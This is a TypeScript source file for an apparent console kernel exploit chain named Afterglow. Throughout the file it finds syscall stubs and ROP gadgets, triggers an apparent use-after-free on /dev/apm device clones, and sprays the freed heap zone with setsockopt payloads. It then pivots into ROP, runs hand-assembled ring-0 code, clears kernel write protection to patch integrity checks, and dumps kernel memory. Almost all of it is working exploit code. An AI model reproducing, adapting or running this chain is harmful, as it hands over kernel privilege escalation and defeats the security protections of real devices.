import { BigInt, fn, gadgets, mem, rop, syscalls, utils } from 'download0/types'
import { sysctlbyname } from 'download0/kernel'
import { libc_addr, libkernel_addr } from 'download0/userland'
import { OFFSETS, PRISON0, ROOTVNODE, SYSENT, VERI_GAP, bootstrap } from 'download0/afterglow_offsets'

/* Afterglow -- the chain, ported from webkitty/src/slopkit-afterglow/afterglow.js. */

const afterglow = (function () {
  // ------------------------------------------------------------ syscalls

  const S = {
    write: 4,
    open: 5,
    close: 6,
    getuid: 24,
    ioctl: 54,
    mprotect: 74,
    socket: 97,
    setsockopt: 105,
    kqueue: 362,
    kevent: 363,
    mmap: 477,
    cpuset_getaffinity: 487,
    cpuset_setaffinity: 488,
    dynlib_get_list: 592,
    dynlib_get_info: 593
  }

  /* Everything per firmware sits in one generated table, src/download0/afterglow_offsets.ts, built from the retail kernel dumps by tools/afterglow_table.py; here it is only shaped into what the chain walks. */
  const KERNEL: Record<string, { anchor: number, swap_rbp: number, prison0: number, rootvnode: number, padding: number }> = {}
  const BOOTSTRAP: Record<string, string> = {}
  const VERI: Record<string, { at: number, was: string, what: string }[]> = {}

  for (const fw in OFFSETS) {
    const o = OFFSETS[fw]
    if (!o) continue
    if (!o.boot || o.anchor === undefined || o.swap === undefined ||
        o.padding === undefined || o.veri === undefined || !o.mmap) continue
    KERNEL[fw] = {
      anchor: o.anchor,
      swap_rbp: o.swap,
      prison0: o.prison0 === undefined ? PRISON0 : o.prison0,
      rootvnode: o.rootvnode === undefined ? ROOTVNODE : o.rootvnode,
      padding: o.padding
    }
    /* The sysmap sites and sysent move between firmwares; the body itself is shared. */
    BOOTSTRAP[fw] = bootstrap(o.mmap, o.sysent === undefined ? SYSENT : o.sysent)
    /* Both veri sites are the same pair of conditional jumps, 0x8eb apart. */
    VERI[fw] = [
      { at: o.veri, was: '74 07', what: 'self verification' },
      { at: o.veri + VERI_GAP, was: '75 41', what: 'delayed panic on suspend' }
    ]
  }

  const GADGETS: Record<string, [number, string]> = {
    pivot: [0x0d2812, '488b67385fc3'],
    rdi: [0x0a6bae, '5fc3'],
    rsi: [0x095560, '5ec3'],
    rdx: [0x04e6d2, '5ac3'],
    rcx: [0x0943ee, '59c3'],
    store: [0x041ceb, '488907c3'],
    load: [0x0120b1, '488b07c3'],
    load8: [0x057fae, '488b4008c3'],
    add: [0x0aaf8b, '4801f8c3'],
    sub: [0x0275b4, '4829f8c3'],
    shr: [0x0a9ba2, '48d3e8c3'],
    shl: [0x0a9b98, '48d3e0c3'],
    memcpy: [0x026ad0, '554889e54889f8'],
    leave: [0x09e59d, 'c9c3']
  }

  /* The read only tail of libc's text: executable, claimed by no header. */
  const HOST = { page: 0x130000, free: 0x130730, last: 0x131000 }

  const TUNE = {
    sprays: 126, // a hard floor: one short of it never lands
    object: 104, // falls into the 128 byte zone the freed clone came from
    window: 0x4000,
    entries: 420,
    stride: 0x90,
    seed: 45,
    spare: 8,
    batch: 60, // setsockopt calls per ROP entry
    ceiling: 63
  }

  const PROBE_NODES = ['/dev/rng', '/dev/urandom', '/dev/random', '/dev/zero', '/dev/null']

  const GATE = 0x0a0; const BODY = 0x0c0; const OUT = 0x400; const FLAG = 0x420; const STAGE = 0x440
  const SIGIL = 0x600D600D

  let K: typeof KERNEL[string] | null = null
  let FW_KEY = ''

  /* Set when the very first probe of the run finds the kernel already open: only a kernel somebody has already patched lets a plain mmap be made RWX. */
  let KERNEL_OPEN = false
  const STATE = { units: {} as Record<number, boolean>, base: null as BigInt | null }

  /* The shot and the core mask of the attempt in flight, kept only so a leak that does not take can undo what userland can before the app goes away. */
  let LAST_SHOT: ReturnType<typeof shooter> | null = null
  let LAST_ALLOWED: number[] = []

  const lines: string[] = []

  function say (m: string) {
    lines.push(m)
    log('[afterglow] ' + m)
  }

  /* The app log is a handful of lines on the TV and never reaches the serial console, so two moments are worth a notification: the start, and a failure. */
  function toast (m: string) {
    try {
      utils.notify(m)
    } catch (e) { /* gone with the sandbox, or no UI */ }
  }

  // -------------------------------------------------- numbers and memory

  function q (lo: number, hi: number) {
    return new BigInt(hi, lo)
  }

  function plus (a: BigInt, n: number) {
    return n < 0 ? a.sub(-n) : a.add(n)
  }

  function text (a: BigInt | null) {
    return a ? a.toString() : 'null'
  }

  function isZero (a: BigInt | null) {
    return !a || (a.lo === 0 && a.hi === 0)
  }

  function same (a: BigInt | null, b: BigInt | null) {
    return !!a && !!b && a.lo === b.lo && a.hi === b.hi
  }

  function inText (a: BigInt | null) {
    return !!a && a.hi >= 0xffffff00 && a.lo !== 0
  }

  function inHeap (a: BigInt | null) {
    return !!a && a.hi >= 0xffff0000 && a.hi < 0xffffff00 && a.lo !== 0
  }

  function rd4 (at: BigInt) {
    return mem.view(at).getUint32(0, true)
  }

  function rd8 (at: BigInt) {
    return mem.view(at).getBigInt(0, true)
  }

  function wr1 (at: BigInt, b: number) {
    mem.view(at).setUint8(0, b & 0xff)
  }

  function wr4 (at: BigInt, n: number) {
    mem.view(at).setUint32(0, n >>> 0, true)
  }

  function rdbuf (at: BigInt, len: number) {
    const out = new Uint8Array(len)
    const dv = mem.view(at)
    let i = 0
    while (i + 4 <= len) {
      const w = dv.getUint32(i, true)
      out[i] = w & 0xff
      out[i + 1] = (w >>> 8) & 0xff
      out[i + 2] = (w >>> 16) & 0xff
      out[i + 3] = (w >>> 24) & 0xff
      i += 4
    }
    while (i < len) { out[i] = dv.getUint8(i); i++ }
    return out
  }

  function wrbuf (at: BigInt, bytes: Uint8Array | number[]) {
    const dv = mem.view(at)
    for (let i = 0; i < bytes.length; i++) dv.setUint8(i, bytes[i]! & 0xff)
  }

  function unhex (s: string) {
    const out = new Uint8Array(s.length / 2)
    for (let i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16)
    return out
  }

  function sameBytes (a: Uint8Array, b: Uint8Array) {
    if (a.length !== b.length) return false
    for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false
    return true
  }

  function pokeAt (buf: { dv: DataView }, off: number, v: BigInt) {
    buf.dv.setUint32(off, v.lo >>> 0, true)
    buf.dv.setUint32(off + 4, v.hi >>> 0, true)
  }

  /* This V8 has no TypedArray.prototype.fill. */
  function wipe (buf: { u8: Uint8Array }, len: number) {
    for (let i = 0; i < len && i < buf.u8.length; i++) buf.u8[i] = 0
  }

  function qAt (buf: { dv: DataView }, off: number) {
    return q(buf.dv.getUint32(off, true), buf.dv.getUint32(off + 4, true))
  }

  function alloc (size: number) {
    const ab = new ArrayBuffer(size)
    const u8 = new Uint8Array(ab)
    const dv = new DataView(ab)
    return { ab, u8, dv, at: utils.get_backing(u8) }
  }

  function cstr (s: string) {
    const b = alloc(s.length + 8)
    for (let i = 0; i < s.length; i++) b.u8[i] = s.charCodeAt(i)
    b.u8[s.length] = 0
    return b
  }

  // ------------------------------------------------------- stubs and calls

  const stubs: Record<number, BigInt> = {}

  function seedStubs () {
    const need: number[] = []
    for (const k in S) {
      const n = (S as Record<string, number>)[k]
      if (n === undefined) continue
      if (!syscalls.map.has(n) && !stubs[n]) need.push(n)
    }
    if (!need.length) return []

    const pending: Record<number, boolean> = {}
    for (let i = 0; i < need.length; i++) pending[need[i]!] = true

    let left = need.length
    const limit = 0x40000
    for (let o = 0; o < limit && left; o += 16) {
      const w0 = rd4(plus(libkernel_addr, o))
      if ((w0 & 0x00ffffff) !== 0xc0c748) continue
      const w1 = rd4(plus(libkernel_addr, o + 4))
      if ((w1 >>> 24) !== 0x49) continue
      const n = ((w0 >>> 24) | ((w1 & 0x00ffffff) << 8)) >>> 0
      if (!pending[n]) continue
      stubs[n] = plus(libkernel_addr, o)
      pending[n] = false
      left--
    }

    const missing: number[] = []
    for (let i = 0; i < need.length; i++) if (pending[need[i]!]) missing.push(need[i]!)
    return missing
  }

  function stubFor (n: number) {
    return stubs[n] || syscalls.map.get(n) || null
  }

  function sc (n: number, ...args: (BigInt | number)[]) {
    const t = stubFor(n)
    if (!t) throw new Error('no libkernel stub for syscall ' + n)
    const call = fn.wrapper.bind({ addr: t, ret: 'bigint', name: 'afterglow' })
    return call(...args) as BigInt
  }

  function i32 (r: BigInt) {
    return r.lo | 0
  }

  function errno () {
    const at = (fn._error as () => BigInt)()
    const e = mem.view(at).getInt32(0, true)
    return e === 0 ? -1 : e
  }

  /* One ROP entry, many syscalls. */
  function runMany (calls: [BigInt, (BigInt | number)[]][]) {
    if (!calls.length) return
    const regs = [gadgets.POP_RDI_RET, gadgets.POP_RSI_RET, gadgets.POP_RDX_RET, gadgets.POP_RCX_RET, gadgets.POP_R8_RET, gadgets.POP_R9_JO_RET]
    const insts: (BigInt | number)[] = []
    for (let i = 0; i < calls.length; i++) {
      insts.push(gadgets.POP_RAX_RET)
      insts.push(0)
      const args = calls[i]![1]
      for (let k = 0; k < args.length; k++) {
        insts.push(regs[k]!)
        insts.push(args[k]!)
      }
      insts.push(calls[i]![0])
    }
    rop.execute(insts, mem.malloc(16), 16)
  }

  // ---------------------------------------------------------- libc gadgets

  function findLib (name: string) {
    const r: { base: BigInt | null, at: string, note: string } = { base: null, at: '', note: '' }
    const list = alloc(4 * 0x300)
    const count = alloc(8)
    wr4(plus(count.at, 0), 0)
    const rv = i32(sc(S.dynlib_get_list, list.at, 0x300, count.at))
    const n = rd4(count.at)
    if (rv !== 0) { r.note = 'dynlib_get_list rv=' + rv; return r }
    if (!n) { r.note = 'the module list came back empty'; return r }

    const info = alloc(0x160)
    for (let i = 0; i < n; i++) {
      wipe(info, 0x160)
      wr4(info.at, 0x160)
      if (i32(sc(S.dynlib_get_info, rd4(plus(list.at, i * 4)), info.at)) !== 0) continue
      let nm = ''
      for (let k = 8; k < 0x100 && info.u8[k] !== 0; k++) nm += String.fromCharCode(info.u8[k]!)
      if (nm !== name) continue
      const b108 = qAt(info, 0x108)
      if (!isZero(b108)) { r.base = b108; r.at = '0x108'; return r }
      /* The segment array does not sit where it does in a game process; let the struct say where the base is rather than guessing. */
      for (let o = 8; o + 8 <= 0x160; o += 8) {
        const c = qAt(info, o)
        if (isZero(c) || c.hi > 0x40) continue
        if ((c.lo & 0x3fff) !== 0) continue
        r.base = c
        r.at = '+0x' + o.toString(16)
        r.note = 'base taken from a grid aligned field'
        return r
      }
      r.note = 'found ' + name + ' but no plausible base in the info struct'
      return r
    }
    r.note = name + ' is not among the ' + n + ' modules'
    return r
  }

  function pinCore () {
    const mask = alloc(16)
    wipe(mask, 16)
    if (i32(sc(S.cpuset_getaffinity, 3, 1, -1, 16, mask.at)) !== 0) {
      return { ok: false, core: -1, allowed: '', cores: [] as number[], note: 'getaffinity failed' }
    }
    let core = -1
    const allowed: number[] = []
    for (let b = 0; b < 128; b++) {
      if ((mask.u8[b >> 3]! >> (b & 7)) & 1) {
        if (core < 0) core = b
        allowed.push(b)
      }
    }
    if (core < 0) return { ok: false, core: -1, allowed: '', cores: [] as number[], note: 'no core in the mask' }

    wipe(mask, 16)
    mask.u8[core >> 3] = 1 << (core & 7)
    const rv = i32(sc(S.cpuset_setaffinity, 3, 1, -1, 16, mask.at))
    return { ok: rv === 0, core, allowed: allowed.join(','), cores: allowed, note: 'setaffinity rv=' + rv }
  }

  // ------------------------------------------------------------- the chain

  function codeAt (pageAt: BigInt, off: number) {
    return {
      at: plus(pageAt, off),
      n: 0,
      reset: function () { this.n = 0; return this },
      byte: function (b: number) { wr1(plus(this.at, this.n), b); this.n++; return this },
      hex: function (s: string) {
        const b = unhex(s)
        for (let i = 0; i < b.length; i++) this.byte(b[i]!)
        return this
      },
      dw: function (v: number) {
        for (let k = 0; k < 4; k++) this.byte(Math.floor(v / Math.pow(256, k)) % 256)
        return this
      },
      qw: function (v: BigInt) { return this.dw(v.lo >>> 0).dw(v.hi >>> 0) }
    }
  }

  type Chain = ReturnType<typeof makeChain>

  function makeChain (buf: ReturnType<typeof alloc>, gad: Record<string, BigInt>) {
    return {
      buf,
      base: buf.at,
      n: 0,
      fix: [] as [number, number][],
      g: gad,

      slot: function (v: BigInt) { pokeAt(this.buf, this.n * 8, v); this.n++; return this.n - 1 },
      num: function (n: number | BigInt) { return this.slot(typeof n === 'number' ? q(n, 0) : n) },
      hole: function () { return this.slot(q(0, 0)) },
      where: function (i: number) { return plus(this.base, i * 8) },
      gad: function (name: string) { return this.slot(this.g[name]!) },
      point: function (hole: number, target: number) { this.fix.push([hole, target]) },

      seal: function () {
        for (let i = 0; i < this.fix.length; i++) {
          pokeAt(this.buf, this.fix[i]![0] * 8, this.where(this.fix[i]![1]))
        }
        this.gad('leave')
      },

      rdi: function (n: number | BigInt) { this.gad('rdi'); return this.num(n) },
      rsi: function (n: number | BigInt) { this.gad('rsi'); return this.num(n) },
      rdx: function (n: number | BigInt) { this.gad('rdx'); return this.num(n) },

      /* rax <- *(rax + off), through the one deref gadget there is */
      follow: function (off: number) {
        const d = off - 8
        if (d >= 0) { this.rdi(d); this.gad('add') } else { this.rdi(-d); this.gad('sub') }
        this.gad('load8')
      },

      save_rax: function (at: BigInt) { this.rdi(at); this.gad('store') },
      load_rax: function (at: BigInt) { this.rdi(at); this.gad('load') },

      /* copy len bytes from wherever rax points to dst, and report the slot that ends up holding the source address */
      grab: function (dst: BigInt, len: number) {
        this.gad('rdi')
        const h = this.hole()
        this.gad('store')
        this.gad('rsi')
        const s = this.hole()
        this.point(h, s)
        this.rdx(len)
        this.rdi(dst)
        this.gad('memcpy')
        return s
      },

      put: function (dst: BigInt, src: BigInt, len: number) {
        this.rdi(dst)
        this.rsi(src)
        this.rdx(len)
        this.gad('memcpy')
      }
    }
  }

  // -------------------------------------------------------------- a shot

  /* One attempt at the bug: the device handles it holds, and the two steps it takes. */
  type Shooter = {
    g: Record<string, BigInt>
    fired: number
    sprayed: number
    devs: number[]
    queues: number[]
    armed: { kq: number, fd: number }[]
    why: string | null
    window: number
    entries: number
    sockaddr: ReturnType<typeof alloc>
    hold: (path: string) => number
    take: (build: (c: Chain) => void, room?: number) => number | null
  }

  /* One attempt at the bug. */
  function shooter (gad: Record<string, BigInt>) {
    const s = {
      g: gad,
      fired: 0,
      sprayed: 0,
      devs: [] as number[],
      queues: [] as number[],
      armed: [] as { kq: number, fd: number }[],
      why: null as string | null,
      window: 0,
      entries: 0,
      sockaddr: alloc(16)
    } as Shooter
    const bs = [16, 2, 0x04, 0xD2, 0x0a, 0, 0, 1]
    for (let i = 0; i < bs.length; i++) s.sockaddr.u8[i] = bs[i]!

    s.hold = function (path: string) {
      const fd = i32(sc(S.open, cstr(path).at, 0))
      if (fd >= 0) this.devs.push(fd)
      return fd
    }

    s.take = function (build: (c: Chain) => void, room?: number) {
      this.why = null
      if (this.hold('/dev/apm') < 0) {
        this.why = 'the clone node refused to open, errno ' + errno()
        return null
      }

      let unit = -1
      let watched = -1
      const refused: string[] = []
      for (let u = TUNE.ceiling; u >= 0; u--) {
        if (STATE.units[u]) continue
        const fd = this.hold('/dev/apm' + u)
        if (fd >= 0) { unit = u; watched = fd; break }
        if (refused.length < 4) refused.push(u + ':e' + errno())
      }
      if (unit < 0) {
        this.why = 'no apm unit among 0..' + TUNE.ceiling + ' (refusals ' + refused.join(' ') + ')'
        return null
      }
      STATE.units[unit] = true
      this.fired++

      const doomed = i32(sc(S.open, cstr('/dev/apm' + unit).at, 0))
      if (doomed < 0) {
        this.why = 'second open of /dev/apm' + unit + ' refused, errno ' + errno()
        return null
      }

      const kq = i32(sc(S.kqueue))
      this.queues.push(kq)
      const ev = alloc(32)
      const arm = function () {
        ev.dv.setUint32(0, watched >>> 0, true)
        ev.dv.setUint32(4, 0, true)
        ev.dv.setUint16(8, 0xFFFF, true)
        ev.dv.setUint16(10, 0x0001, true)
        ev.dv.setUint32(12, 0, true)
        for (let i = 16; i < 32; i++) ev.u8[i] = 0
        return i32(sc(S.kevent, kq, ev.at, 1, 0, 0, 0))
      }
      const armed = arm()
      if (armed === 0) s.armed.push({ kq, fd: watched })
      if (armed !== 0) {
        this.why = 'kevent would not arm on unit ' + unit + ', rv=' + armed + ' errno ' + errno()
        return null
      }

      /* Everything that is not a 128 byte allocation happens before the free. */
      const ropBuf = alloc(room || 0x400)
      const frame = alloc(0x100)
      wipe(frame, 0x100)
      const c = makeChain(ropBuf, this.g)
      c.num(0)
      build(c)
      c.seal()
      pokeAt(frame, 0x38, ropBuf.at)

      const body = alloc(TUNE.object)
      wipe(body, TUNE.object)
      pokeAt(body, 0x38, this.g.pivot!)
      pokeAt(body, 0x58, frame.at)

      const req = alloc(40)
      req.dv.setUint32(0, 1, true)
      req.dv.setUint32(4, 0, true)
      pokeAt(req, 8, this.sockaddr.at)
      req.dv.setUint32(16, 16, true)
      pokeAt(req, 24, body.at)
      req.dv.setUint32(32, TUNE.object, true)

      for (let i = 0; i < TUNE.seed; i++) {
        if (this.hold('/dev/apm') < 0) break
      }

      const socks: number[] = []
      for (let i = 0; i < TUNE.sprays; i++) {
        const fd = i32(sc(S.socket, 2, 2, 0))
        if (fd < 0) break
        socks.push(fd)
      }

      const stub = stubFor(S.setsockopt)
      const groups: [BigInt, (BigInt | number)[]][][] = []
      if (stub) {
        const calls: [BigInt, (BigInt | number)[]][] = []
        for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i]!, 17, 128, req.at, 40]])
        for (let i = 0; i < calls.length; i += TUNE.batch) groups.push(calls.slice(i, i + TUNE.batch))
      }

      const t0 = Date.now()
      sc(S.close, doomed)
      if (stub) {
        for (let i = 0; i < groups.length; i++) runMany(groups[i]!)
      }
      const t1 = Date.now()
      this.window = t1 - t0
      this.entries = stub ? groups.length : socks.length

      for (let i = 0; i < TUNE.spare; i++) this.hold('/dev/apm')

      this.sprayed = socks.length
      const r = arm()
      for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]!)
      say('    window ' + this.window + ' ms for ' + socks.length + ' setsockopt in ' +
        this.entries + ' entries')
      return r
    }

    return s
  }

  function ran (r: number | null) {
    return r !== null && r === -1
  }

  // --------------------------------------------- ring 0 through syscall 11

  /* The gate: one body buffer in the host page and the calls the chain makes through it. */
  type Ring0 = {
    at: BigInt
    body: ReturnType<typeof codeAt>
    begin: () => ReturnType<typeof codeAt>
    run: () => boolean
    out: () => BigInt
    thread: () => BigInt | null
    base: () => BigInt | null
    copy: (dst: BigInt, src: BigInt, len: number, guarded: boolean) => boolean
    read: (at: BigInt, len?: number) => Uint8Array | null
    read_v: (at: BigInt) => BigInt | null
    write: (at: BigInt, bytes: Uint8Array) => boolean
    write_v: (at: BigInt, v: BigInt) => boolean
  }

  function openRing0 (roomAt: BigInt) {
    const r = { at: roomAt, body: codeAt(roomAt, BODY) } as Ring0

    /* The gate is entered with rax = 0 (indirect syscall), rdi = 11, rsi = the body. */
    codeAt(roomAt, GATE).hex('4831c0').hex('4989ca').hex('0f05').hex('c3')

    r.begin = function () { return this.body.reset() }

    r.run = function () {
      this.body.hex('48b8').qw(plus(this.at, FLAG)).hex('c700').dw(SIGIL).hex('31c0').hex('c3')
      wr4(plus(this.at, FLAG), 0)
      const call = fn.wrapper.bind({ addr: plus(this.at, GATE), ret: 'bigint', name: 'afterglow-gate' })
      call(11, plus(this.at, BODY))
      return rd4(plus(this.at, FLAG)) === (SIGIL >>> 0)
    }

    r.out = function () { return rd8(plus(this.at, OUT)) }

    r.thread = function () {
      this.begin().hex('48ba').qw(plus(this.at, OUT)).hex('48893a')
      return this.run() ? this.out() : null
    }

    r.base = function () {
      const c = this.begin()
      c.hex('b9').dw(0xc0000082).hex('0f32')
      c.hex('48c1e220').hex('89c0').hex('4809c2')
      c.hex('48b8').qw(plus(this.at, OUT)).hex('488910')
      return this.run() ? plus(this.out(), -0x1c0) : null
    }

    /* rep movsb inside the write protection bracket, so the same primitive serves kernel data and kernel text. */
    r.copy = function (dst: BigInt, src: BigInt, len: number, guarded: boolean) {
      const c = this.begin()
      if (guarded) c.hex('0f20c0').hex('4825').dw(0xfffeffff).hex('0f22c0')
      c.hex('48bf').qw(dst)
      c.hex('48be').qw(src)
      c.hex('48b9').qw(q(len % 0x100000000, Math.floor(len / 0x100000000)))
      c.hex('fc').hex('f3a4')
      if (guarded) c.hex('0f20c0').hex('480d').dw(0x00010000).hex('0f22c0')
      return this.run()
    }

    r.read = function (at: BigInt, len?: number) {
      const n = len || 8
      if (!this.copy(plus(this.at, STAGE), at, n, false)) return null
      return rdbuf(plus(this.at, STAGE), n)
    }

    r.read_v = function (at: BigInt) {
      const s = this.read(at, 8)
      if (!s) return null
      return q(s[0]! + s[1]! * 256 + s[2]! * 65536 + s[3]! * 16777216,
        s[4]! + s[5]! * 256 + s[6]! * 65536 + s[7]! * 16777216)
    }

    r.write = function (at: BigInt, bytes: Uint8Array) {
      wrbuf(plus(this.at, STAGE), bytes)
      return this.copy(at, plus(this.at, STAGE), bytes.length, true)
    }

    r.write_v = function (at: BigInt, v: BigInt) {
      const b = new Uint8Array(8)
      let lo = v.lo >>> 0
      let hi = v.hi >>> 0
      for (let i = 0; i < 4; i++) { b[i] = lo % 256; lo = Math.floor(lo / 256) }
      for (let i = 4; i < 8; i++) { b[i] = hi % 256; hi = Math.floor(hi / 256) }
      return this.write(at, b)
    }

    return r
  }

  // ----------------------------------------------------------- teardown

  /* Every attempt leaves device handles and queues behind. */
  const OFF_STUB = 0x100; const OFF_DEVS = 0x110; const OFF_QUEUES = 0x170
  const RET0 = 0x00c3c031 // xor eax,eax ; ret

  type Gate = Ring0

  function rehangRing0 (k: Gate, room: BigInt, ofs: BigInt, list: number[], from: BigInt, copy: BigInt) {
    if (!list.length || list.length > 256 || !from) return null
    for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]!)
    const c = k.begin()
    c.hex('31c0') // moved = 0
    c.hex('48be').qw(plus(room, STAGE)) // rsi = the fd list
    c.hex('48b9').qw(q(list.length % 0x100000000, Math.floor(list.length / 0x100000000)))
    c.hex('49b8').qw(ofs) // r8  = open file array
    c.hex('49b9').qw(from) // r9  = the table to replace
    c.hex('49ba').qw(copy) // r10 = our copy
    c.hex('4885c9').hex('7421').hex('486316').hex('4883c604').hex('48ffc9')
    c.hex('4d8b1cd0').hex('4d85db').hex('74e8').hex('4d394b08').hex('75e2')
    c.hex('4d895308').hex('ffc0').hex('ebda')
    c.hex('48ba').qw(plus(room, OUT)).hex('488902')
    if (!k.run()) return null
    return rd4(plus(room, OUT))
  }

  function countOffRing0 (k: Gate, room: BigInt, ofs: BigInt, list: number[], copy: BigInt) {
    if (!list.length || list.length > 256) return null
    for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]!)
    const c = k.begin()
    c.hex('31c0')
    c.hex('48be').qw(plus(room, STAGE))
    c.hex('48b9').qw(q(list.length % 0x100000000, Math.floor(list.length / 0x100000000)))
    c.hex('49b8').qw(ofs)
    c.hex('49ba').qw(copy)
    c.hex('4885c9').hex('741d').hex('486316').hex('4883c604').hex('48ffc9')
    c.hex('4d8b1cd0').hex('4d85db').hex('7406').hex('4d395308').hex('74e2')
    c.hex('ffc0').hex('ebde')
    c.hex('48ba').qw(plus(room, OUT)).hex('488902')
    if (!k.run()) return null
    return rd4(plus(room, OUT))
  }

  function teardown (k: Gate, kbase: BigInt, ofs: BigInt, devs: number[], queues: number[], room: BigInt) {
    if (!K) return false
    const kat = function (rva: number) { return plus(kbase, rva) }
    const fileOf = function (fd: number) { return k.read_v(plus(ofs, fd * 8)) }

    const stub = kat(K.padding + OFF_STUB)
    const dtab = kat(K.padding + OFF_DEVS)
    const qtab = kat(K.padding + OFF_QUEUES)

    say('[t] reading the padding at ' + text(stub))
    const there = k.read_v(stub)
    if (!there) { say('[t] kernel text not readable at ' + text(stub)); return false }
    say('[t] it holds ' + text(there))
    if ((there.lo >>> 0) === (RET0 >>> 0)) {
      say('[t] the stub is already there from an earlier run')
    } else if (isZero(there)) {
      if (!k.write_v(stub, q(RET0, 0))) { say('[t] kernel text not writable'); return false }
      const back = k.read_v(stub)
      if (!back || (back.lo >>> 0) !== (RET0 >>> 0)) { say('[t] the stub did not stick'); return false }
    } else {
      say('[t] something else is at ' + text(stub) + ': ' + text(there))
      return false
    }

    const clone = function (from: BigInt, to: BigInt, what: string) {
      for (let i = 0; i <= 10; i++) {
        let v = k.read_v(plus(from, i * 8))
        if (!v) { say('[t] ' + what + ' unreadable at +0x' + (i * 8).toString(16)); return false }
        if (i === 7) v = stub // fo_close
        if (!k.write_v(plus(to, i * 8), v)) { say('[t] ' + what + ' not writable'); return false }
      }
      const c = k.read_v(plus(to, 0x38))
      return c !== null && same(c, stub)
    }

    /* Taking the table from the first handle is wrong on a second run: that one already points at our copy, and every handle still on the original would then look foreign and be skipped. */
    const original = function (list: number[], copy: BigInt) {
      for (let i = 0; i < list.length; i++) {
        const f = fileOf(list[i]!)
        if (f && inHeap(f)) {
          const cur = k.read_v(plus(f, 0x08))
          if (cur && inText(cur) && !same(cur, copy)) return cur
        }
      }
      return null
    }
    const ready = function (copy: BigInt) {
      const c = k.read_v(plus(copy, 0x38))
      return c !== null && same(c, stub)
    }
    const rehang = function (list: number[], from: BigInt | null, copy: BigInt) {
      let movedN = 0
      for (let i = 0; i < list.length; i++) {
        const f = fileOf(list[i]!)
        const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null
        if (cur && same(cur, copy)) movedN++
        else if (cur && from && same(cur, from) && k.write_v(plus(f!, 0x08), copy!)) movedN++
      }
      return movedN
    }

    say('[t] looking for the device table across ' + devs.length + ' handles')
    const devOps = original(devs, dtab)
    if (devOps) {
      if (!ready(dtab) && !clone(devOps, dtab, 'device table')) return false
    } else if (!ready(dtab)) {
      say('[t] no device table to copy -- nothing done')
      return false
    }
    let moved = rehangRing0(k, room, ofs, devs, devOps || dtab, dtab)
    if (moved === null) { say('[t] rehanging one at a time'); moved = rehang(devs, devOps, dtab) }
    say('[t] ' + moved + ' of ' + devs.length + ' handles on the copy')

    let movedq = 0
    if (queues.length) {
      const qOps = original(queues, qtab)
      if (qOps && !same(qOps, devOps || qtab)) {
        if (ready(qtab) || clone(qOps, qtab, 'queue table')) movedq = rehang(queues, qOps, qtab)
      } else if (ready(qtab)) movedq = queues.length
    }
    say('[t] ' + movedq + ' of ' + queues.length + ' queues on the copy')

    /* A neutralised close entry is not the whole story: exit1() also runs knote_fdclose() for every descriptor, and that does not go through fo_close. */
    let notes = 0
    for (let i = 0; i < queues.length; i++) {
      const f = fileOf(queues[i]!)
      if (!f || !inHeap(f)) continue
      const kq = k.read_v(f) // f_data sits at the front
      if (!kq || !inHeap(kq)) continue
      const w = k.read_v(plus(kq, 0xa0))
      if (!w) continue
      if ((w.hi >>> 0) === 0 || k.write_v(plus(kq, 0xa0), q(w.lo, 0))) notes++
    }
    say('[t] note lists emptied on ' + notes + ' of ' + queues.length + ' queues')

    let left = countOffRing0(k, room, ofs, devs, dtab)
    if (left === null) {
      left = 0
      for (let i = 0; i < devs.length; i++) {
        const f = fileOf(devs[i]!)
        const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null
        if (!(cur && same(cur, dtab))) left++
      }
    }
    if (left === 0) { say('[t] all ' + devs.length + ' handles are on the copy'); return true }
    say('[t] ' + left + ' handles are still on the original -- the app must not go away')
    return false
  }

  /* Written on success: the boot that the chain rooted, as kern.boottime. */
  const BOOT_STAMP = '/data/afterglow_boot.txt'

  function boot_seconds () {
    try {
      const buf = mem.malloc(0x10)
      const size = mem.malloc(0x8)
      mem.view(size).setBigInt(0, new BigInt(0, 0x10), true)
      if (sysctlbyname('kern.boottime', buf, size, 0, 0)) return 0
      return mem.view(buf).getUint32(0, true)
    } catch (e) {
      log('[afterglow] kern.boottime unavailable: ' + (e as Error).message)
      return 0
    }
  }

  /* The two reports are written where GoldHEN's FTP can pick them up: root on success, the stage log on failure. */
  function save_to (path: string, body: string) {
    try {
      const fd = (fn.open as unknown as (p: BigInt, f: number, m: number) => BigInt)(
        utils.cstr(path), 0x601, 0o666)
      if (fd.lt(0)) return false
      ;(fn.write as unknown as (fd: BigInt, b: BigInt, n: number) => BigInt)(fd, utils.cstr(body), body.length)
      ;(fn.close as unknown as (fd: BigInt) => BigInt)(fd)
      log('[afterglow] saved ' + path)
      return true
    } catch (e) {
      log('[afterglow] write of ' + path + ' failed: ' + (e as Error).message)
      return false
    }
  }

  // -------------------------------------------------------- the text dump

  /* The kernel text, written on demand. */
  const DUMP_DEFAULT = 0x0c00000
  const DUMP_CHUNK = 0x10000

  /* Copies `len` bytes of kernel memory from `src` into our own buffer at `dst`. */
  type DumpReader = (src: BigInt, dst: BigInt, len: number) => boolean

  function dumpText (readInto: DumpReader, kbase: BigInt, want: number, source: string) {
    const total = want > 0 ? want : DUMP_DEFAULT
    const path = '/data/afterglow_text.bin'
    const fd = i32(sc(S.open, cstr(path).at, 0x601, 0o666))
    if (fd < 0) { say('[d] cannot open ' + path + ', errno ' + errno()); return -1 }
    const buf = alloc(DUMP_CHUNK)
    let done = 0
    while (done < total) {
      const n = Math.min(DUMP_CHUNK, total - done)
      if (!readInto(plus(kbase, done), buf.at, n)) {
        say('[d] read stopped at +0x' + done.toString(16))
        break
      }
      const w = i32(sc(S.write, fd, buf.at, n))
      if (w !== n) {
        say('[d] write stopped at +0x' + done.toString(16) + ', rv=' + w + ' errno ' + errno())
        break
      }
      done += n
    }
    sc(S.close, fd)
    say('[d] ' + source + ': ' + done + ' bytes from ' + text(kbase))

    /* The dump is raw bytes, so the mapping has to live somewhere: a sidecar with the firmware, the reader and the base the file starts at. */
    save_to('/data/afterglow_text.txt',
      'firmware=' + FW_KEY + '\nsource=' + source + '\nbase=' + text(kbase) + '\nbytes=' + done +
      '\nchunk=' + DUMP_CHUNK + '\nnote=file offset N is kbase + N\n')
    return done > 0 ? done : -1
  }

